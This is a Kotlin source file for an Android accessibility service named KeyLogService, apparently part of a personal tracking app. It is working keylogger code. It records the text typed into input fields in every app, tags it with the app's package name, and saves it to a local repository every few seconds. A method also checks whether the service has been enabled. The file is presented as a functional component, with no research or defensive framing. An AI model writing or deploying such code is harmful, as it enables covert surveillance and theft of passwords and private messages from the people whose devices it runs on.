package com.personal.tracker

import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent
import android.os.Handler
import android.os.Looper
import android.text.TextUtils

class KeyLogService : AccessibilityService() {

    private val handler = Handler(Looper.getMainLooper())
    private val buffer = StringBuilder()
    private var lastApp: String = ""

    private val flushRunnable = Runnable {
        flushBuffer()
        scheduleFlush()
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        scheduleFlush()
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        event ?: return
        when (event.eventType) {
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                flushBuffer()
                lastApp = packageNameOf(event)
            }
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                if (event.className?.toString()?.contains("EditText") == true) {
                    val text = event.text?.joinToString("") { it.toString() } ?: return
                    val app = packageNameOf(event)
                    if (app.isNotEmpty()) lastApp = app
                    if (text.isNotEmpty()) {
                        buffer.append(text)
                    }
                }
            }
        }
    }

    private fun packageNameOf(event: AccessibilityEvent): String =
        event.packageName?.toString() ?: lastApp

    private fun flushBuffer() {
        val text = buffer.toString().trim()
        if (text.isEmpty()) return
        DataRepository(this).insertKey(lastApp, text)
        buffer.clear()
    }

    private fun scheduleFlush() {
        handler.postDelayed(flushRunnable, 3000)
    }

    override fun onInterrupt() {
        handler.removeCallbacks(flushRunnable)
        flushBuffer()
    }

    override fun onDestroy() {
        handler.removeCallbacks(flushRunnable)
        flushBuffer()
        super.onDestroy()
    }

    companion object {
        fun isEnabled(context: android.content.Context): Boolean {
            val settings = android.provider.Settings.Secure.getString(
                context.contentResolver,
                android.provider.Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
            ) ?: return false
            return TextUtils.SimpleStringSplitter('\n').let { splitter ->
                splitter.setString(settings)
                splitter.any { it.equals(context.packageName + "/.KeyLogService", true) }
            }
        }
    }
}